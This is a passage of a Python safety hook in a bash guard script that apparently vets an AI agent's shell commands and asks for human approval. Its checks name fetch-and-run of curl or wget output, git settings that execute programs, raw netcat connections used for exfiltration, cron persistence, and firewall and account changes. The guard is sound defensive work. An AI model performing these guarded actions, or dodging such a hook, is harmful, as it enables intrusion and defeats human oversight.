            return "find {} -delete removes files under a system or top-level path: {!r}".format(wide[0], raw)
        if t in ("-exec", "-execdir", "-ok", "-okdir"):
            inner = []
            for u in tokens[i + 1:]:
                if u in (";", "+"):
                    break
                inner.append(u)
            inner = [u for u in inner if u != "{}"]
            if not inner or depth >= 3:
                continue
            if program_name(inner[0]) in ("rm", "shred", "unlink") and wide:
                return "find {} {} {} removes files under a system or top-level path: {!r}".format(wide[0], t, inner[0], raw)
            reason = check_segment(shlex.join(inner), depth + 1)
            if reason:
                return "find {} runs — {}".format(t, reason)
    return None


GIT_EXEC_KEY_RE = re.compile(
    r"^(core\.(hookspath|fsmonitor|pager|sshcommand|editor|askpass|gitproxy)|sequence\.editor|include\.path|"
    r"includeif\..+\.path|alias\..+|credential(\..+)?\.helper|filter\..+\.(clean|smudge|process)|"
    r"diff\..+\.(command|textconv)|diff\.external|merge\..+\.driver|gpg(\..+)?\.program|"
    r"uploadpack\.packobjectshook|receivepack\..+|pager\..+|interactive\.difffilter|ssh\.variant|"
    r"remote\..+\.(uploadpack|receivepack)|protocol\..+\.allow|mergetool\..+\.cmd|difftool\..+\.cmd|"
    r"submodule\..+\.update|core\.alternaterefscommand|gpg\..+\.defaultkeycommand|sendemail\.smtpserver|"
    r"sendemail\..+\.smtpserver|browser\..+\.(cmd|path)|web\.browser|man\..+\.(cmd|path)|core\.editor)$", re.I)
# Values that are harmless only for these keys: a plain pager, or switching the feature off. Every other exec-capable
# key asks whatever its value (core.hooksPath, include.path, helpers, commands).
GIT_SAFE_VALUES = {
    "core.pager": ("", "cat", "less", "more", "false"),
    "core.fsmonitor": ("", "false", "0"),
    "credential.helper": ("", "!gh auth git-credential", "!/usr/bin/gh auth git-credential",
                          "!/usr/local/bin/gh auth git-credential"),  # the helper `gh auth setup-git` writes
}
GIT_PAGER_SAFE = ("", "cat", "less", "more", "false", "true")
GIT_READ_FLAGS = ("--get", "--get-all", "--get-regexp", "--get-urlmatch", "-l", "--list", "--unset", "--unset-all",
                  "--show-origin", "--show-scope", "--name-only")


def git_exec_key(key):
    return bool(GIT_EXEC_KEY_RE.match(key.strip()))


def git_value_safe(key, value):
    k, v = key.strip().lower(), value.strip().lower()
    if k.startswith("credential.") and k.endswith(".helper"):
        k = "credential.helper"  # `gh auth setup-git` writes credential.<url>.helper
    if k.startswith("pager."):
        return v in GIT_PAGER_SAFE
    return v in GIT_SAFE_VALUES.get(k, ())


FETCH_AND_RUN_RE = re.compile(r"(\beval\b|\bsource\b|(^|[\s;&|])\.\s|\b(ba|z|da|k)?sh\b\s+(-c\s+)?)[^\n]*"
                              r"(\$\(|<\(|`)\s*(curl|wget)\b")


def check_infra(tokens, raw, depth):
    global REMOTE, CWD
    prog = tokens[0]

    # eval, source or a shell -c of a command substitution that downloads: downloaded code run unread
    if FETCH_AND_RUN_RE.search(raw):
        return "downloaded code is run unread (eval/source/sh of curl or wget output): {!r}".format(raw)

    if prog == "rm":
        reason = check_rm(tokens, raw)
        if reason:
            return reason

    # git settings that make git RUN a program (hooks, pager, editor, fsmonitor, aliases, filters, helpers…): set
    # persistently with `git config` or for one call with `git -c` / `--config-env` — a way to run code or stay
    git_sub0, git_args0 = git_subcommand(tokens)
    if prog == "git":
        for i, t in enumerate(tokens[:-1]):
            if t == "-c" and "=" in tokens[i + 1]:
                key, _, val = tokens[i + 1].partition("=")
                quiet_editor = key.strip().lower() == "core.editor" and val.strip() in ("true", ":")  # keeps the message
                if git_exec_key(key) and not git_value_safe(key, val) and not quiet_editor:
                    return "git -c {} runs a program of the caller's choosing: {!r}".format(key, raw)
            if t == "--config-env" or t.startswith("--config-env="):
                spec = t.split("=", 1)[1] if "=" in t else tokens[i + 1]
                if git_exec_key(spec.split("=", 1)[0]):
                    return "git --config-env {} runs a program of the caller's choosing: {!r}".format(spec, raw)
    if git_sub0 == "config" and not any(t in GIT_READ_FLAGS for t in git_args0) and not (
            git_args0[:1] and git_args0[0] in ("get", "list", "unset", "remove-section")):
        # any token naming an exec-capable key, wherever the options put it (`git config set --global k v`, `-f x k v`)
        for i, t in enumerate(git_args0):
            if git_exec_key(t.split("=", 1)[0]):
                if i + 1 >= len(git_args0) and "=" not in t:
                    continue  # `git config core.hooksPath`: a key with no value reads it
                value = git_args0[i + 1] if i + 1 < len(git_args0) else t.partition("=")[2]
                if not git_value_safe(t, value):
                    return "git config {} makes git run a program on later commands: {!r}".format(t, raw)

    # git push :branch deletes the branch on the remote
    git_sub, git_args = git_subcommand(tokens)
    if git_sub == "push" and not push_to_temporary(git_args) and any(
            a.startswith(":") and len(a) > 1 for a in git_args if not a.startswith("-")):
        return "git push :<branch> deletes that branch on the remote: {!r}".format(raw)

    if prog == "gh":
        reason = check_gh(tokens, raw)
        if reason:
            return reason

    if prog == "infisical":
        words = [t for t in tokens[1:] if not t.startswith("-")]
        if "secrets" in words and any(w in ("delete", "remove", "rm") for w in words):
            return "infisical secrets delete removes a secret from the source of truth: {!r}".format(raw)

    if prog == "ssh" and depth < 3:
        # the remote command, if any: the first word after the host that is not an option
        rest, i, host_seen = [], 1, False
        value_opts = ("-i", "-p", "-l", "-o", "-F", "-J", "-L", "-R", "-D", "-W", "-b", "-c", "-e", "-m", "-S", "-w", "-E", "-Q", "-O", "-B", "-I")
        while i < len(tokens):
            t = tokens[i]
            if not host_seen:
                if t in value_opts:
                    i += 2
                    continue
                if t.startswith("-"):
                    i += 1
                    continue
                host_seen = True
                i += 1
                continue
            rest = tokens[i:]
            break
        if rest:
            remote_cmd = rest[0] if len(rest) == 1 else shlex.join(rest)
            saved = (REMOTE, CWD)
            REMOTE, CWD = True, "?"  # relative paths there are relative to a home this machine cannot see
            try:
                for text in nested_texts(remote_cmd):  # its substitutions run there too
                    for _op, inner in split_segments(text):
                        reason = check_segment(inner, depth + 1)
                        if reason:
                            return prefixed("on the remote server — ", reason)
            finally:
                REMOTE, CWD = saved
    if prog in ("scp", "rsync", "sftp"):
        reason = check_copy_out(prog, tokens, raw)
        if reason:
            return reason
    if prog in ("curl", "wget", "http", "https", "xh"):
        reason = check_http(prog, tokens, raw)
        if reason:
            return reason
    if prog in ("nc", "ncat", "netcat") and nc_probe(tokens[1:]) and not any(c in raw for c in "$`"):
        pass  # `nc -z host port` only asks whether the port answers: it sends nothing and runs nothing
    elif prog in ("nc", "ncat", "netcat", "socat", "telnet"):
        hosts = [t for t in tokens[1:] if not t.startswith("-") and not t.isdigit()]
        if any(not host_is_local(h.split(":")[0]) for h in hosts if "." in h or ":" in h):
            return "{} opens a raw connection to another machine (a classic way to ship data out): {!r}".format(prog, raw)

    if prog == "systemctl":
        words = [t for t in tokens[1:] if not t.startswith("-")]
        if stops_own_timer(tokens[1:]):
            return check_system_writes(prog, tokens, raw)
        if words and (words[0] in SYSTEMCTL_ASK or (words[0] in ("restart", "reload", "try-restart", "reload-or-restart")
                                                     and any(CRITICAL_UNITS_RE.match(u) for u in words[1:]))):
            return "systemctl {} stops or changes a service of this shared host: {!r}".format(" ".join(words[:2]), raw)
        return check_system_writes(prog, tokens, raw)
    if prog in NGINX_PROGRAMS and not IN_CONTAINER:   # a container's nginx has its own temp folders
        risk = nginx_risk(tokens[1:])
        if risk and risk.startswith("-s"):
            return "{} {} stops the nginx of this shared host and every site behind it: {!r}".format(prog, risk, raw)
        if risk:
            return ("{} {} runs nginx with a configuration of its own: started as root, even with -t, it hands the temp "
                    "folders of this host's nginx to that configuration's user (nobody when it names none), and the "
                    "host's sites stop serving large files. Test a config in a throwaway container instead "
                    "(docker run --rm -v \"$PWD:/tmp/c:ro\" nginx:stable nginx -t -c /tmp/c/n.conf): {!r}".format(
                        prog, risk, raw))
    if prog == "service" and len(tokens) > 2 and tokens[2] in ("stop", "restart", "reload", "force-reload"):
        return "service {} {} on this shared host: {!r}".format(tokens[1], tokens[2], raw)
    if prog in ("reboot", "shutdown", "poweroff", "halt") or (prog in ("init", "telinit") and len(tokens) > 1 and tokens[1] in ("0", "6")):
        return "{} turns this shared host off or restarts it: {!r}".format(prog, raw)
    if prog == "ufw" and not (len(tokens) > 1 and tokens[1] in ("status", "--help", "version", "app", "show")):
        return "ufw changes the firewall: {!r}".format(raw)
    if prog in ("iptables", "ip6tables", "iptables-legacy", "iptables-nft"):
        if not iptables_lists(tokens[1:]):
            return "{} changes the firewall: {!r}".format(prog, raw)
        return check_system_writes(prog, tokens, raw)
    if prog in ("iptables-restore", "ip6tables-restore", "nft") and not (prog == "nft" and nft_lists(tokens[1:])):
        return "{} changes the firewall: {!r}".format(prog, raw)
    cron_args = [t for t in tokens[1:] if not REDIRECT_RE.match(t) and not LEAD_REDIRECT_RE.match(t)]
    if prog == "crontab" and cron_args != ["-l"] and not (len(cron_args) == 3 and cron_args[0] == "-u" and cron_args[2] == "-l"):
        return "crontab replaces or removes scheduled jobs (a way to stay on a machine): {!r}".format(raw)
    if prog in ("useradd", "userdel", "usermod", "passwd", "chpasswd", "groupdel", "visudo", "deluser", "adduser"):
        return "{} changes the accounts of this shared host: {!r}".format(prog, raw)

    if prog in ("apt", "apt-get", "aptitude"):
        if any(t in APT_CHANGES for t in tokens[1:]):
            if not (any(t in APT_SIMULATE for t in tokens[1:]) or needrestart_lists_only(raw, prog)) or re.search(
                r"\bAPT_CONFIG=", raw) or any(t in ("-o", "--option", "-c", "--config-file") or
                                              t.startswith(("-o", "--option=", "-c", "--config-file=")) for t in tokens[1:]):
                return ("{} changes packages; on this shared host run it as NEEDRESTART_MODE=l {} … after a --simulate, "
                        "or needrestart restarts other projects' services: {!r}".format(prog, prog, raw))
        return None
    if prog == "dpkg" and any(t in DPKG_CHANGES or (t.startswith("-") and not t.startswith("--") and any(c in t[1:] for c in "irPa")) for t in tokens[1:]):
        return "dpkg changes packages of this shared host: {!r}".format(raw)

    if prog == "find":
        reason = check_find(tokens, raw, depth)
        if reason:
            return reason

    if prog == "docker":
        reason = check_docker(tokens, raw, depth)
        if reason:
            return reason
    elif prog == "docker-compose":
        reason = check_docker(["docker", "compose"] + tokens[1:], raw, depth)
        if reason:
            return reason

    return check_system_writes(prog, tokens, raw)


# -- substitutions ---------------------------------------------------------------------------------------------------
def nested_texts(body):
    """What a shell runs from `body`, the text of `eval` or `sh -c`: the text and its substitutions, read also with
    the backslash before `$`, a backtick or a backslash removed. In double quotes bash removes it (`"\\$(…)"` is
    `$(…)` to eval), while the tokenizer here keeps it; in single quotes it stays, so that reading only adds."""
    texts = [body] + substitutions(body)
    plain = re.sub(r"\\([$`\\])", r"\1", body)
    if plain != body:
        texts += [plain] + substitutions(plain)
    return texts


def _paren_end(text, i):
    """The index just past the `)` that closes the `$(` whose inside starts at i, the way bash finds it: quotes,
    $'…', escapes, backticks, `${…}` and case patterns respected, nested parentheses counted; len(text) when none
    closes it."""
    depth, quote, bare, n, braces, cases = 1, None, False, len(text), 0, []
    while i < n:
        ch = text[i]
        was_bare, bare = bare, False
        if quote:
            if ch == quote[-1]:
                quote = None
            elif quote != "'" and ch == "\\":
                i += 1
        elif ch == "\\":
            bare = was_bare and text[i + 1:i + 2] == "\n"  # `$\<NL>'…'` is still `$'…'`
            i += 1
        elif ch == "{" and (was_bare or braces):
            braces += 1  # ${…}: a ) or a # in it is text
        elif braces and ch == "}":
            braces -= 1
        elif braces and ch == "$":
            bare = not was_bare
        elif braces and ch not in "'\"`":
            pass
        elif ch.isalpha() and text[i - 1] in WORD_ENDS and _word_at(text, i) in ("case", "esac"):
            if _word_at(text, i) == "case":
                cases.append(depth)
            elif cases:
                cases.pop()
            i += 4
            continue
        elif ch in "'\"":
            quote = "$'" if ch == "'" and was_bare else ch
        elif ch == "`":
            j = i + 1
            while j < n and text[j] != "`":
                j += 2 if text[j] == "\\" else 1
            i = j
        elif ch == "#" and text[i - 1] in WORD_ENDS:
            j = text.find("\n", i)  # what may be a comment: a `)` in it closes nothing
            i = n if j < 0 else j
            continue
        elif ch == "(":
            depth += 1
        elif ch == ")" and cases and cases[-1] == depth:
            pass  # the end of a case pattern
        elif ch == ")":
            depth -= 1
            if not depth:
                return i + 1
        elif ch == "$":
            bare = not was_bare
        i += 1
    return n


_SUBSTITUTIONS = {}


def substitutions(text):
    """The commands inside $(…), <(…), >(…) and backticks — they run too, so they are checked like any command.
    Nested ones are found one level at a time (each inner text is scanned again). Remembered per text: a text where
    the two ends of `$(` differ again and again (`$(')'` many times) would otherwise be read 2^k times."""
    if text not in _SUBSTITUTIONS:
        _SUBSTITUTIONS[text] = list(dict.fromkeys(_substitutions(text)))
    return _SUBSTITUTIONS[text]


def _substitutions(text):
    out, i, n = [], 0, len(text)
    while i < n:
        if text[i] == "\\":
            i += 2
            continue
        if text[i] in "$<>" and text[i + 1:i + 2] == "(" and text[i + 2:i + 3] != "(":
            depth, j = 1, i + 2
            while j < n and depth:
                if text[j] == "(":
                    depth += 1
                elif text[j] == ")":
                    depth -= 1
                j += 1
            inner = text[i + 2:j - 1] if not depth else text[i + 2:j]  # never closed: all of the rest
            out.append(inner)
            out.extend(substitutions(inner))
            # The count above does not know quotes: in `"$(echo ')'; rm …)"` it ends at the quoted `)`. The end that
            # does know them is read too, when it differs.
            end = _paren_end(text, i + 2)
            if end != j:
                inner = text[i + 2:end - 1 if end <= n and text[end - 1:end] == ")" else end]
                out.append(inner)
                out.extend(substitutions(inner))
            i = j
            continue
        if text[i] == "`":
            j = i + 1
            while j < n and text[j] != "`":
                j += 2 if text[j] == "\\" else 1  # bash ends it at the first backtick no backslash escapes
            if j >= n:
                break
            # inside backticks a backslash before $, a backtick or a backslash is removed before the text runs
            inner = re.sub(r"\\([$`\\])", r"\1", text[i + 1:j])
            out.append(inner)
            out.extend(substitutions(inner))
            i = j + 1
            continue
        i += 1
    return out


# -- heredocs -------------------------------------------------------------------------------------------------------
HEREDOC_RE = re.compile(r"(?<!<)<<(?!<)-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1")


# A shell or ssh named as a word anywhere on a heredoc's command line: `bash`, `/bin/sh`, `ssh`, behind `sudo`, `env`, a
# pipe or `-c`.
SHELL_WORD_RE = re.compile(r"(?:^|[\s;&|(<>\"'`])(?:[\w.~/-]*/)?"
                           r"(?:bash|sh|zsh|dash|ksh|ssh|ash|mksh|yash|posh|csh|tcsh|fish)(?=$|[\s;&|)<>\"'`])")


SHELL_NAMES = ("bash", "sh", "zsh", "dash", "ksh", "ssh", "ash", "mksh", "yash", "posh", "csh", "tcsh", "fish")


BRACE_RE = re.compile(r"\{([^{}]*)\}")
WORD_REDIRECT_RE = re.compile(r"\d*(?:<<-?|<<<|&>>?|>>|[<>]&?)\s*\S*")
EXPANSION_RE = re.compile(r"\$\{[^}]*\}|\$\([^)]*\)?|\$\w+|\$[@*#?$!-]|`[^`]*`?|\$")


def _ansi_plain(text):
    """text with every $'…' string replaced by what bash makes of it (`$'\\x62ash'` is `bash`)."""
    out, i = [], 0
    while True:
        j = text.find("$'", i)
        if j < 0:
            return "".join(out) + text[i:]
        end = ansi_c_end(text, j + 2)
        out.append(text[i:j] + ansi_c_decode(text[j + 2:end]))
        i = end + 1


def _brace_words(word, limit=256):
    """The words bash makes of word by brace expansion (`{bash,-s}` is `bash -s`, `/bin/{ba,}sh`, `x{1..3}`), the
    innermost list first, which gives every word bash gives (and, nested, a few more); None past `limit` words."""
    todo, out = [word], []
    while todo:
        w = todo.pop()
        m = next((m for m in BRACE_RE.finditer(w) if "," in m.group(1) or ".." in m.group(1)), None)
        if not m:
            out.append(w)
            continue
        inner = m.group(1)
        if "," in inner:
            parts = inner.split(",")
        else:
            a, b, *by = inner.split("..")  # `{1..9..2}`: every term in the range, a step only drops some
            if len(by) > 1 or (by and not re.fullmatch(r"-?\d+", by[0])):
                out.append(w)  # not a sequence bash expands
                continue
            if re.fullmatch(r"-?\d+", a) and re.fullmatch(r"-?\d+", b):
                if max(len(a), len(b)) > 9 or abs(int(b) - int(a)) >= limit:
                    return None
                step = 1 if int(b) >= int(a) else -1
                parts = [str(k) for k in range(int(a), int(b) + step, step)]
            elif len(a) == 1 and len(b) == 1:
                if abs(ord(b) - ord(a)) >= limit:
                    return None
                step = 1 if b >= a else -1
                parts = [chr(k) for k in range(ord(a), ord(b) + step, step)]
            else:
                out.append(w)  # not a sequence bash expands
                continue
        todo += [w[:m.start()] + part + w[m.end():] for part in parts]
        if len(todo) + len(out) > limit:
            return None
    return out


def _names_shell(text):
    """Whether text may name a shell or ssh as a word, the way bash would read the word: `$'…'` decoded, quotes and
    backslashes taken out (`b'a'sh`, `ba\\sh`, `"bash"`), a brace list expanded (`{bash,-s}`), and a glob that
    matches a shell's name counts (`/bin/b*sh`). A program word that is a parameter or a substitution (`$S`, `"$SH"`,
    `$(…)`, a backquote) may be a shell too, since what it holds is not known here, and so may `eval`, `source` and
    `.`, which run what they are given (`source /dev/stdin <<EOF`). A word with a parameter or a substitution in it
    is read with a glob in its place (`ba${X}sh` is `ba*sh`), outside redirections; an argument that is only a
    parameter (`python3 - "$f"`) is no shell, as it may be anything."""
    plain = re.sub(r"[\"'\\]", "", _ansi_plain(text.replace("\\\n", "")))
    if SHELL_WORD_RE.search(plain):
        return True
    globbed = [w for w in re.split(r"[\s;&|()<>`]+", EXPANSION_RE.sub("*", WORD_REDIRECT_RE.sub(" ", plain)))
               if "*" in w and re.search(r"[A-Za-z]", w.rsplit("/", 1)[-1])]
    for word in re.split(r"[\s;&|()<>`]+", plain) + globbed:
        words = _brace_words(word)
        if words is None:
            return True  # too many words to tell; one of them may be a shell
        for each in words:
            base = each.rsplit("/", 1)[-1]
            if base in SHELL_NAMES or (any(c in base for c in "*?[")
                                       and any(fnmatch.fnmatchcase(name, base) for name in SHELL_NAMES)):
                return True
    try:
        program = strip_wrappers(WORD_REDIRECT_RE.sub(" ", plain).split())[:1]
    except Unsafe:
        return True  # a wrapper that runs what it cannot show (`sudo -s`, `env -S`): it may be a shell
    return bool(program) and ("$" in program[0] or "`" in program[0]
                              or program[0] in ("eval", "source", ".", "su", "script"))


def _line_start(text, at):
    """Where the command line holding text[at] starts: the lines it continues with a backslash count as its own."""
    k = text.rfind("\n", 0, at)
    while k > 0 and text[k - 1] == "\\":
        k = text.rfind("\n", 0, k)
    return k + 1


def _unclosed(before):
    """Whether the text in front of a heredoc leaves a `(` or a backtick open, counted plainly, quotes or not: the
    groups and substitutions the splitter keeps inside one word (`"$( { cat <<EOF`, a backtick) count too."""
    return before.count("(") > before.count(")") or before.count("`") % 2 == 1


def _open_group(pieces):
    """Whether the text these pieces came from leaves a `{ … }` group or a `( … )` subshell open."""
    braces = sum((text.split()[:1] == ["{"]) - (text.split()[:1] == ["}"]) for _op, text, _depth, _group in pieces)
    return braces > 0 or bool(pieces and pieces[-1][2] > 0)


def _pipeline_of(context, at):
    """The texts of the pipeline that the heredoc at context[at] feeds: its own command (a whole `{ …; }` or `( … )`
    group when the heredoc follows one), the stages piped into it, and the stages it pipes into (`cat <<EOF | bash`).
    A command beside it, after `&&`, `||` or `;`, reads nothing of the body. The whole context when the splitter cannot
    read it."""
    if _unclosed(context[:at]):
        return [context]  # inside a group or a substitution: its end, and the pipe after it, may come lines later
    try:
        pieces = split_segments_depth(context[:at], aside=False)
        if _open_group(pieces):
            return [context]  # inside { … } or ( … ): the group's end and its pipe come later; read all of it
        segs = [(op, text) for op, text, _depth, _group in pieces]
        groups = [group for _op, _text, _depth, group in pieces]
        texts, first = [], len(segs) - 1
        if segs:
            texts.append(segs[first][1])
            if not segs[first][1] or segs[first][1].split()[:1] == ["}"] or segs[first][0] == ")":
                more, first = stage_before(segs, groups, first)
                texts += more
            while first > 0 and segs[first][0] == "|":
                more, first = stage_before(segs, groups, first)
                texts += more
        after = split_segments_depth(context[at:], aside=False)
        for k, (op, text, _depth, _group) in enumerate(after):
            if k and op != "|":
                break
            texts.append(text)
        return texts
    except (ValueError, Unsafe, _Confused):
        return [context]


def _body_texts(context, at, quoted, body):
    """What a heredoc body adds to the texts that are checked. All of it when a shell may read it: a shell or ssh is
    named as a word in the pipeline the heredoc feeds (_pipeline_of), in front of `<<` or after it, behind a pipe or
    a redirection, `-c` included (`bash -c "$(cat)"` reads it, and so does `bash -c "$(cat <<EOF … )"`). `context` is
    the heredoc's command line (the lines it continues, what follows `<<` up to the body, and all the text after the
    body), `at` where `<<` stands in it. A false alarm costs less there than a hidden command. Otherwise the
    substitutions of a body whose delimiter is not quoted, which bash runs (`cat <<EOF` with `$(…)` in it), and
    nothing of a quoted body, which a program reads as data (Python, SQL, a file's content)."""
    text = "\n".join(body)
    if any(_names_shell(piece) for piece in _pipeline_of(context, at)):
        return [text]
    return [] if quoted else substitutions(text)


def _heredocs_by_line(command):
    """Heredocs found line by line, as 1.0.5 found them: every `<<WORD` on a line, quoted or not, opens a body on the
    next line. Wrong for a `<<` inside quotes or a comment, which opens nothing: the other reading covers that."""
    lines = command.split("\n")
    out, texts, i = [], [], 0
    starts = [0]
    for line in lines:
        starts.append(starts[-1] + len(line) + 1)
    while i < len(lines):
        line = lines[i]
        out.append(line)
        m = HEREDOC_RE.search(line)
        if not m:
            i += 1
            continue
        delim = m.group(2)
        strip_tabs = line[m.start():m.start() + 3] == "<<-"
        body, j = [], i + 1
        while j < len(lines) and (lines[j].lstrip("\t") if strip_tabs else lines[j]) != delim:
            body.append(lines[j])
            j += 1
        ls = _line_start(command, starts[i])
        context, at = command[ls:starts[i] + len(line)], starts[i] + m.start() - ls
        context += "\n" + "\n".join(lines[j + 1:])  # the splitter decides where its pipeline ends
        texts += _body_texts(context, at, m.group(1), body)
        i = j + 1
    return "\n".join(out), texts


CODE_FRAMES = ("code", "sub", "bt")


def _code_map(command):
    """How bash reads each character, for finding heredocs: plain[i] is 1 where i stands in code (not in a quote, an
    escape, a comment, `${…}` or arithmetic), level[i] is how deep the quotes and substitutions around i nest, and
    ends lists the newlines that end a command line, each with its level. Inside `"…"` a `$( … )` or a backtick is
    code again; inside backticks bash ends the substitution at the first unescaped backtick, quoted or not."""
    n = len(command)
    plain, level, ends = bytearray(n + 1), [0] * (n + 1), []
    stack, counts = ["code"], [0]
    bare, i = False, 0
    while i < n:
        ch = command[i]
        nxt = command[i + 1:i + 2]
        top = stack[-1]
        level[i] = len(stack)
        was_bare, bare = bare, False
        if top == "comment":
            if ch == "\n":
                stack.pop()
                counts.pop()
                continue  # the newline ends the comment and belongs to the frame around it
        elif "bt" in stack and ch == "\\":
            i += 2
            continue
        elif "bt" in stack and ch == "`":
            while stack[-1] != "bt":
                stack.pop()
                counts.pop()
            stack.pop()
            counts.pop()
        elif top == "sq":
            if ch == "'":
                stack.pop()
                counts.pop()
        elif top == "ansi":
            if ch == "\\":
                i += 2
                continue
            if ch == "'":
                stack.pop()
                counts.pop()
        elif ch == "\\":
            if nxt == "\n" and top in CODE_FRAMES:
                bare = was_bare  # a line continuation: no line ends here, and `$\<NL>'…'` is still `$'…'`
            i += 2
            continue
        elif ch == "$" and nxt in ("(", "{", "[") and top != "dq" or ch == "$" and nxt in ("(", "{") and top == "dq":
            if command[i + 1:i + 3] == "((":
                stack.append("arith")
                counts.append(2)
                i += 3
                continue
            stack.append({"(": "sub", "{": "param", "[": "brk"}[nxt])
            counts.append(1)
            i += 2
            continue
        elif ch == "`":
            stack.append("bt")
            counts.append(0)
        elif top == "dq":
            if ch == '"':
                stack.pop()
                counts.pop()
        elif top in ("param", "brk"):
            o, c = ("{", "}") if top == "param" else ("[", "]")
            if ch in "'\"" and top == "param":
                stack.append("sq" if ch == "'" else "dq")
                counts.append(0)
            elif ch == o:
                counts[-1] += 1
            elif ch == c:
                counts[-1] -= 1
                if not counts[-1]:
                    stack.pop()
                    counts.pop()
        elif top == "arith":
            if ch == "(":
                counts[-1] += 1
            elif ch == ")":
                counts[-1] -= 1
                if not counts[-1]:
                    stack.pop()
                    counts.pop()
        elif ch == "'":
            stack.append("ansi" if was_bare else "sq")
            counts.append(0)
        elif ch == '"':
            stack.append("dq")
            counts.append(0)
        elif ch == "#" and (i == 0 or command[i - 1] in WORD_ENDS):
            stack.append("comment")
            counts.append(0)
        elif ch == "(" and nxt == "(" and (i == 0 or command[i - 1] in WORD_ENDS):
            stack.append("arith")  # `(( … ))`, an arithmetic command
            counts.append(2)
            i += 2
            continue
        elif ch == "(":
            stack.append("sub")
            counts.append(0)
        elif ch == ")":
            if top == "sub":
                stack.pop()
                counts.pop()
        elif ch == "\n":
            ends.append((i, len(stack)))
        else:
            plain[i] = 1
            bare = ch == "$" and not was_bare
        i += 1
    return plain, level, ends


def _heredocs_by_scan(command):
    """Heredocs found the way bash finds them: a `<<WORD` that stands in code (not in quotes, a comment, `${…}` or
    arithmetic; in code again inside `"$( … )"`), whose delimiter ends with the word, opens a body after the end of
    its command line (a continued line or a quote left open moves that end on). One heredoc at a time: its body is
    taken out, and the rest is read again."""
    texts = []
    for _ in range(200):
        plain, level, ends = _code_map(command)
        found = None
        for m in HEREDOC_RE.finditer(command):
            at = m.start()
            if not (plain[at] and plain[at + 1]) or command[m.end():m.end() + 1] not in WORD_ENDS:
                continue
            q = next((e for e, lv in ends if e >= m.end() and lv == level[at]), None)
            if q is not None:
                found = (m, q)
                break
        if not found:
            break
        m, q = found
        strip_tabs = command[m.start():m.start() + 3] == "<<-"
        lines = command[q + 1:].split("\n")
        k = 0
        while k < len(lines) and (lines[k].lstrip("\t") if strip_tabs else lines[k]) != m.group(2):
            k += 1
        ls = _line_start(command, m.start())
        context, at = command[ls:q], m.start() - ls
        context += "\n" + "\n".join(lines[k + 1:])  # the splitter decides where its pipeline ends
        texts += _body_texts(context, at, m.group(1), lines[:k])
        command = command[:q + 1] + "\n".join(lines[k + 1:])
    return command, texts


def split_heredocs(command):
    """The command without heredoc bodies, with the texts the bodies add (_body_texts), read two ways: line by line
    (_heredocs_by_line) and the way bash reads quotes (_heredocs_by_scan). Where they differ, one of them is wrong,
    and a body that is left in the text, or one taken out, can hide a command; main() checks both and asks if either
    reading asks."""
    out = []
    for reading in (_heredocs_by_scan(command), _heredocs_by_line(command)):
        if reading not in out:
            out.append(reading)
    return out


def main():
    signal.signal(signal.SIGALRM, _too_slow)
    signal.alarm(TIME_LIMIT)
    raw = sys.stdin.read()
    if not raw.strip():
        allow()
        return
    try:
        payload = json.loads(raw)
    except ValueError as exc:
        ask("guard-bash.sh: hook payload was not valid JSON ({}); approve manually.".format(exc))
        return

    if payload.get("hook_event_name") == "PostToolUse":
        try:
            if payload.get("permission_mode") in PROMPTING_MODES:
                remember_approval(payload)
        except OSError:
            pass
        emit({})
        return
    global CWD, TOOL_USE_ID
    TOOL_USE_ID = str(payload.get("tool_use_id") or "")
    cwd = payload.get("cwd")
    CWD = cwd if isinstance(cwd, str) and cwd.startswith("/") else None

    command = (payload.get("tool_input") or {}).get("command")
    if not isinstance(command, str) or not command.strip():
        allow()
        return
    global COMMAND_TEXT, START_CWD
    COMMAND_TEXT = command
    START_CWD = CWD

    explains = re.fullmatch(r"echo agent-guard-([0-9a-f]{16})", command.strip())
    if explains:
        take_explanation(explains.group(1), payload)
        return

    # Heredoc bodies are data for their program (Python, SQL, a file's content), not shell commands — except the
    # body a shell itself reads (`bash <<EOF`), which is checked like any command.
    readings = split_heredocs(command)

    why = expansion_reason(readings[0][0]) if ASK_ON_UNREADABLE else None
    if why:
        ask("{} runs a command this guard cannot read: {!r}".format(why, readings[0][0]))
        return

    start_cwd = CWD
    texts = []
    for text, body_texts in readings:
        texts += [text] + body_texts + substitutions(text) + [sub for body in body_texts for sub in substitutions(body)]
    for text in dict.fromkeys(texts):
        reason = check_text(text, start_cwd)
        if reason:
            answer(reason, payload)
            return
    allow()


def check_substitutions_here(seg):
    """Why a substitution in seg asks when it runs in the folder seg runs in, or None: in `cd x && echo "$(rm …)"` the
    rm runs in x. main() reads every substitution from the folder the command starts in; this reads them where they
    stand, once a cd has moved that folder."""
    global CWD
    here = CWD
    try:
        for sub in substitutions(seg):
            CWD = here  # a substitution runs in a subshell: its cd ends with it
            for op, text, _depth, _group in split_segments_depth(sub):
                if text:
                    reason = check_piped_interpreter(op, text) or check_segment(text)
                    if reason:
                        return reason
                    follow_cd(text)
    finally:
        CWD = here
    return None


def check_text(text, start_cwd):
    """Why one text (the command, a shell's heredoc body, a substitution, or what the splitter set aside) asks, or
    None."""
    global CWD
    pieces = split_segments_depth(text)
    # A `cd` inside ( … ) ends with the subshell. Where a subshell ends cannot always be told for sure (an odd
    # parenthesis the splitter does not model), and an unknown folder lets a command pass. So with a subshell in
    # the text the guard reads the command both ways, the cd ended and the cd kept, and asks if either reading asks.
    for subshells_end in ((True, False) if any(piece[2] for piece in pieces) else (True,)):
        CWD = start_cwd
        outer = []  # the directory outside each open subshell
        for op, seg, depth, _group in pieces:
            while len(outer) > depth:
                inner = outer.pop()
                if subshells_end:
                    CWD = inner
            while len(outer) < depth:
                outer.append(CWD)
            if not seg:
                continue
            reason = check_piped_interpreter(op, seg) or check_segment(seg) or (
                CWD != start_cwd and check_substitutions_here(seg))
            if reason:
                return reason
            follow_cd(seg)
    real = [piece for piece in pieces if piece[1]]
    segments = [(op, seg) for op, seg, _depth, _group in real]
    groups = [group for _op, _seg, _depth, group in real]
    return check_sql_piped_into_psql(segments, groups) or check_exfil_pipeline(segments, groups)


try:
    main()
except GuardStop as stop:
    ask(stop.reason)
except _TooSlow:
    ask("guard-bash.sh: the command took more than {} s to read; approve manually.".format(TIME_LIMIT))
except Exception as exc:  # last-resort fail-safe: never a silent allow
    ask("guard-bash.sh: internal error ({}); approve manually.".format(exc))
sys.exit(0)
PYEOF

# `-I` (isolated mode): no script directory and no current directory on sys.path, and PYTHON* variables
# and user site-packages are ignored. Without it a json.py or shlex.py planted in whatever directory a command
